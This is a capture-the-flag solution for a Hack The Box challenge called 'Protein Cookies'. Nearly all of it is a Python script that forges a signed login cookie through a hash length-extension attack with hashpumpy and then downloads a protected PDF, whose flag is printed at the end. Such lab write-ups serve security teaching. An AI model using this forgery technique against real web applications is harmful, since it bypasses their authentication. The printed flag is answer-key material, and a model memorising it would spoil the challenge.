# PoC :  Protein Cookies

```python
import base64, hashpumpy, urllib.request

HOST = "http://154.57.164.74:33623"

# 1. get guest cookie
import http.cookiejar, urllib.request
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.open(HOST + "/")
cookie = [c for c in cj if c.name == "login_info"][0].value
payload_b64, hash_b64 = cookie.split(".")
payload = base64.b64decode(payload_b64)
hexdigest = base64.b64decode(hash_b64).decode()

# 2. length extend
new_hex, new_msg = hashpumpy.hashpump(hexdigest, payload, b"&isLoggedIn=True", 16)
forged = base64.b64encode(new_msg).decode() + "." + base64.b64encode(new_hex.encode()).decode()

# 3. fetch program
req = urllib.request.Request(HOST + "/program")
req.add_header("Cookie", "login_info=" + forged)
resp = opener.open(req)
open("flag.pdf", "wb").write(resp.read())
print("saved flag.pdf")
```

Then `pdftotext flag.pdf -` reveals `HTB{l1ght_w31ght_b4b3h!}`.